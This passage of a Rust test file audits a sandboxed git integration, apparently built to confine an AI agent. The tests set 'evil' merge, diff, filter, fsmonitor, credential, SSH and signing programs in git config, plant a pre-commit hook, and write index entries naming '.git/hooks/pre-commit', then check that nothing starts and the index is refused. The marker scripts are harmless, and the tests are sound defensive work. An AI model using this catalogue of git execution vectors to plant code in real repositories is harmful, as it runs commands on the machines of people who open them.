    assert!(at > record && at < body_end);
}

/// Audit of P5, D2: every key of the audit that names a program, set in
/// the repository, and the panel's every gesture (status, the stash and
/// putting it back over a conflict, the diff of the proposed message, a
/// switch, a commit): nothing starts. By construction: the profile lets
/// git start its own binary and helpers only (`exec_list`).
#[cfg(target_os = "macos")]
#[test]
fn no_program_a_configuration_names_starts() {
    let bench = bench();
    let marks = bench.marks.clone();
    let program = |name: &str| {
        let path = marks.join(format!("{name}.sh"));
        std::fs::write(
            &path,
            format!(
                "#!/bin/sh\ntouch '{}'\ncat >/dev/null 2>&1\nexit 0\n",
                marks.join(name).display()
            ),
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        path.display().to_string()
    };
    // A stash commit signed with SSH, which `stash list` reads every
    // refresh.
    let head = out(&bench.repo, &["rev-parse", "HEAD"]).trim().to_string();
    let tree = out(&bench.repo, &["rev-parse", "HEAD^{tree}"])
        .trim()
        .to_string();
    let signed = format!(
        "tree {tree}\nparent {head}\nauthor P <p@e.org> 1 +0000\ncommitter P <p@e.org> 1 +0000\ngpgsig -----BEGIN SSH SIGNATURE-----\n U1NIU0lHAAAAAQ==\n -----END SSH SIGNATURE-----\n\nWIP on main: x\n"
    );
    let mut child = test_git()
        .current_dir(&bench.repo)
        .args([
            "hash-object",
            "-t",
            "commit",
            "-w",
            "--stdin",
            "--literally",
        ])
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    {
        use std::io::Write as _;
        child
            .stdin
            .take()
            .unwrap()
            .write_all(signed.as_bytes())
            .unwrap();
    }
    let commit = String::from_utf8(child.wait_with_output().unwrap().stdout).unwrap();
    sh(
        &bench.repo,
        &[
            "update-ref",
            "--create-reflog",
            "-m",
            "WIP on main: x",
            "refs/stash",
            commit.trim(),
        ],
    );
    std::fs::create_dir_all(bench.repo.join(".git/info")).unwrap();
    std::fs::write(
        bench.repo.join(".git/info/attributes"),
        "a.txt merge=evil diff=evil\n*.bin filter=evil\n",
    )
    .unwrap();
    for (key, name) in [
        ("merge.evil.driver", "mergedrv"),
        ("diff.evil.command", "diffcmd"),
        ("diff.evil.textconv", "textconv"),
        ("diff.external", "extdiff"),
        ("filter.evil.clean", "clean"),
        ("filter.evil.smudge", "smudge"),
        ("filter.evil.process", "process"),
        ("gpg.ssh.program", "sshprog"),
        ("gpg.x509.program", "x509prog"),
        ("gpg.program", "gpgprog"),
        ("core.pager", "pager"),
        ("core.editor", "editor"),
        ("sequence.editor", "seqeditor"),
        ("core.fsmonitor", "fsmonitor"),
        ("core.sshCommand", "sshcmd"),
        ("core.askPass", "askpass"),
        ("credential.helper", "credential"),
        ("gpg.ssh.defaultKeyCommand", "keycmd"),
    ] {
        sh(&bench.repo, &["config", key, &program(name)]);
    }
    sh(&bench.repo, &["config", "log.showSignature", "true"]);
    sh(&bench.repo, &["config", "core.hooksPath", ".git/hooks"]);
    hook(
        &bench.repo.join(".git/hooks"),
        "pre-commit",
        &marks.join("hook"),
    );
    let repo = open(&bench);
    let _ = git::status(&repo);
    let _ = git::stashes(&repo);
    // A stash put back over a conflicting commit: the merge driver's turn.
    std::fs::write(bench.repo.join("a.txt"), "stash\n").unwrap();
    let _ = git::stash_push(&repo, "wip", false);
    std::fs::write(bench.repo.join("a.txt"), "head\n").unwrap();
    let _ = git::stage(&repo, &["a.txt".to_string()], true);
    let _ = git::commit(&repo, "head", Hooks::Off);
    let _ = git::stash_act(&repo, 0, StashAction::Pop);
    std::fs::write(bench.repo.join("a.txt"), "again\n").unwrap();
    let _ = git::stage(&repo, &["a.txt".to_string()], true);
    let _ = git::staged_diff(&repo, 64 * 1024);
    let _ = git::create_branch(&repo, "side", true);
    let _ = git::commit(&repo, "on side", Hooks::Off);
    let _ = git::signs(&repo);
    let started: Vec<String> = marked(&bench)
        .into_iter()
        .filter(|name| !name.ends_with(".sh") && name != "bin")
        .collect();
    assert!(
        started.is_empty(),
        "a configured program started: {started:?}"
    );
    // The closed list itself: git's binary and its helpers, nothing more.
    let profile = crate::code::repo_git::jail_profile_for_tests();
    let exec: Vec<&str> = profile
        .split("(allow process-exec\n")
        .nth(1)
        .unwrap()
        .split(")\n(deny mach-lookup)")
        .next()
        .unwrap()
        .lines()
        .collect();
    assert_eq!(exec.len(), 2, "{exec:?}");
    assert!(exec[1].ends_with("/libexec/git-core\")"), "{exec:?}");
}

/// Audit of P5, D8 (M3): a signing setting git cannot read is taken as
/// signing, and the commit refused.
#[test]
fn an_unreadable_signing_setting_refuses_the_commit() {
    let bench = bench();
    sh(&bench.repo, &["config", "commit.gpgsign", "maybe"]);
    std::fs::write(bench.repo.join("a.txt"), "two\n").unwrap();
    let repo = open(&bench);
    git::stage(&repo, &["a.txt".to_string()], true).unwrap();
    assert!(git::signs(&repo));
    assert_eq!(
        git::commit(&repo, "x", Hooks::Off).unwrap_err().code,
        "code_git_signing"
    );
}

/// Audit of P5, D8 (M4): an answer of `check-attr` that leaves a path out
/// counts every path as filtered.
#[test]
fn a_partial_answer_of_check_attr_counts_every_path() {
    let paths = vec!["a.txt".to_string(), "b.bin".to_string()];
    let full = b"a.txt\0filter\0unspecified\0b.bin\0filter\0lfs\0";
    assert_eq!(
        crate::code::repo_git::filtered_answer(full, &paths),
        ["b.bin"]
    );
    let partial = b"a.txt\0filter\0unspecified\0";
    assert_eq!(
        crate::code::repo_git::filtered_answer(partial, &paths),
        paths
    );
    assert_eq!(crate::code::repo_git::filtered_answer(b"", &paths), paths);
}

/// Audit of P5, D8 (M6): an index that names a file inside a `.git`
/// (written by hand, as the agent could outside the jail) is refused
/// before anything uses it.
#[test]
fn an_index_that_names_a_file_inside_git_is_refused() {
    let bench = bench();
    let blob = out(&bench.repo, &["rev-parse", "HEAD:a.txt"])
        .trim()
        .to_string();
    for name in ["sub/.git/config", "sub/.GIT/hooks/pre-commit", ".git/x"] {
        write_index(&bench.repo.join(".git/index"), &blob, &["a.txt", name]);
        let repo = open(&bench);
        assert_eq!(
            repo.index_is_plain().unwrap_err().code,
            "code_git_index_unsafe",
            "{name}"
        );
    }
    write_index(&bench.repo.join(".git/index"), &blob, &["a.txt"]);
    assert!(open(&bench).index_is_plain().is_ok());
}

/// An index (version 2) naming `names`, each the blob `oid`, with its
/// checksum: what git reads without checking the names.
fn write_index(path: &Path, oid: &str, names: &[&str]) {
    let mut names: Vec<&str> = names.to_vec();
    names.sort_unstable();
    let mut bytes = Vec::new();
    bytes.extend_from_slice(b"DIRC");
    bytes.extend_from_slice(&2_u32.to_be_bytes());
    bytes.extend_from_slice(&(names.len() as u32).to_be_bytes());
    let oid: Vec<u8> = (0..oid.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&oid[i..i + 2], 16).unwrap())
        .collect();
    for name in names {
        let start = bytes.len();
        bytes.extend_from_slice(&[0_u8; 24]);
        bytes.extend_from_slice(&0o100644_u32.to_be_bytes());
        bytes.extend_from_slice(&[0_u8; 12]);
        bytes.extend_from_slice(&oid);
        bytes.extend_from_slice(&(name.len() as u16).to_be_bytes());
        bytes.extend_from_slice(name.as_bytes());
        let length = bytes.len() - start;
        let padded = (length + 8) / 8 * 8;
        bytes.resize(start + padded, 0);
    }
    let digest = sha1_smol::Sha1::from(&bytes).digest().bytes();
    bytes.extend_from_slice(&digest);
    std::fs::write(path, bytes).unwrap();
}
